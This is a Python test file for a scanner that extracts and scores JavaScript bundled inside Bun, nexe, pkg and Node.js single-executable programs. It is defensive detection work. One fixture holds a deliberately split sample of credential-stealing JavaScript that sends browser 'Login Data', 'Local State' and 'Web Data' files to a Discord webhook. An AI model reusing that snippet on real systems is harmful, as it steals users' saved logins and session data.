# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The JavaScript in programs that bring their own engine (jspack.py). The "programs" are empty space with the marks of each maker, made in
memory and never written to the disk; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import json
import struct
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
import jspack as J

P = lambda s: s.replace('~~', '')
ROOM = b'\0' * J.SMALL
STEALS = P("const a = ['Login~~ Data', 'Local~~ State', 'Web~~ Data']; const to = 'https://disc~~ord.com/api/web~~hooks/1/x'; for (const f of a) send(to, f);").encode()
PLAIN = b"const http = require('http'); http.createServer((q, s) => s.end('hello')).listen(8080);"


def bun(code, step=52, ready=False, name=b'B:/~BUN/root/index.js', extra=b''):
    body = name + b'\0' + code + b'\0'
    at, files = len(name) + 1, [(name, 0, len(name), len(name) + 1, len(code))]
    if extra:
        n = len(body)
        body += b'B:/~BUN/root/a.node\0' + extra + b'\0'
        files.append((None, n, 19, n + 20, len(extra)))
    mods, table = len(body), b''
    for _, n_at, n_len, c_at, c_len in files:
        table += struct.pack('<8I', n_at, n_len, 0 if ready else c_at, 0 if ready else c_len, 0, 0, c_at if ready else 0, c_len if ready else 0).ljust(step, b'\0')
    body += table
    assert at
    return ROOM + J._BUN + ROOM[:100] + body + struct.pack('<QIIIIII', len(body), mods, len(table), 0, 0, 0, 0) + J._BUN + b'\0' * 500


def nexe(code):
    return ROOM + code + b'rest' + J._NEXE + struct.pack('<2d', len(code), 4)


def pkg(code):
    files = {'C:\\snapshot\\a\\index.js': {'1': [0, len(code)], '3': [len(code), 5]}}
    pre = b'(function(){})({' + json.dumps(files, separators=(',', ':')).encode()[1:] + b')'
    head = "var PAYLOAD_POSITION = '%-20d' | 0; var PAYLOAD_SIZE = '%-20d' | 0; var PRELUDE_POSITION = '%-20d' | 0; var PRELUDE_SIZE = '%-20d' | 0;"
    start = J.SMALL + 400
    top = (head % (start, len(code) + 5, start + len(code) + 5, len(pre))).encode()
    return ROOM + top.ljust(400) + code + b'stats' + pre


def sea(code, skip=8):
    name = b'C:\\a\\bundle.js'
    return ROOM + J._SEA + b'\0' * (skip - 4) + struct.pack('<Q', len(name)) + name + struct.pack('<Q', len(code)) + code


def found(data):
    maker, files = J.files(data, (J.SMALL, len(data)))
    return maker, [bytes(data[at:at + n]) for _, at, n in files]


class JavaScriptPrograms(unittest.TestCase):
    def test_the_code_is_found(self):
        for maker, data in (('Bun', bun(PLAIN)), ('Bun', bun(PLAIN, 36)), ('Bun', bun(PLAIN, ready=True)), ('nexe', nexe(PLAIN)), ('pkg', pkg(PLAIN)),
                            ('Node.js', sea(PLAIN)), ('Node.js', sea(PLAIN, 9))):
            with self.subTest(maker):
                got = found(data)
                self.assertEqual(got[0], maker)
                self.assertIn(PLAIN, got[1])

    def test_an_engine_without_code(self):
        for data in (ROOM, ROOM + J._BUN + ROOM[:500], ROOM + J._NEXE + b'\xff' * 16, ROOM + b"PAYLOAD_POSITION = '99999999999'; PAYLOAD_SIZE = '5'", ROOM + J._SEA * 9, b'MZ'):
            self.assertEqual(J.files(data, (0, len(data))), ('', []))

    def rate(self, data):
        r = E.new_result('')
        E.packed_javascript(r, data, E.new_ctx(), 0)
        E.finalize(r)
        return r

    def test_what_the_code_does_counts(self):
        for make in (bun, nexe, pkg):
            with self.subTest(make.__name__):
                self.assertGreaterEqual(self.rate(make(STEALS))['score'], 45)
                self.assertEqual(self.rate(make(PLAIN))['score'], 0)
        self.assertGreaterEqual(self.rate(bun(STEALS, ready=True))['score'], 45)

    def test_programs_packed_with_it(self):
        r = E.new_result('')
        subs = E.packed_javascript(r, bun(PLAIN, extra=b'MZ' + b'\0' * 500), E.new_ctx(), 0)
        self.assertEqual(len(subs), 1)

    def test_code_that_only_the_engine_can_read(self):
        name = b'B:/~BUN/root/cli'
        body = b'\1' * 2_000_000 + name + b'\0'
        row = struct.pack('<8I', 2_000_000, len(name), 1_000_000, 0, 0, 0, 0, 0).ljust(52, b'\0')
        data = ROOM + body + row + struct.pack('<QIIIIII', len(body) + 52, len(body), 52, 0, 0, 0, 0) + J._BUN
        self.assertTrue(self.rate(data)['incomplete'])
        self.assertFalse(self.rate(bun(PLAIN))['incomplete'])

    def test_damaged_ones_do_not_take_long(self):
        start = time.perf_counter()
        for data in (ROOM + J._SEA * 300000, ROOM + J._BUN * 90000, ROOM + b"PAYLOAD_POSITION = '1'; PAYLOAD_SIZE = '9'; PRELUDE_POSITION = '1'; PRELUDE_SIZE = '9999999'" + b'"/a":{"0":[1,1],' * 90000):
            J.files(data, (0, len(data)))
        self.assertLess(time.perf_counter() - start, 8)


if __name__ == '__main__':
    unittest.main()
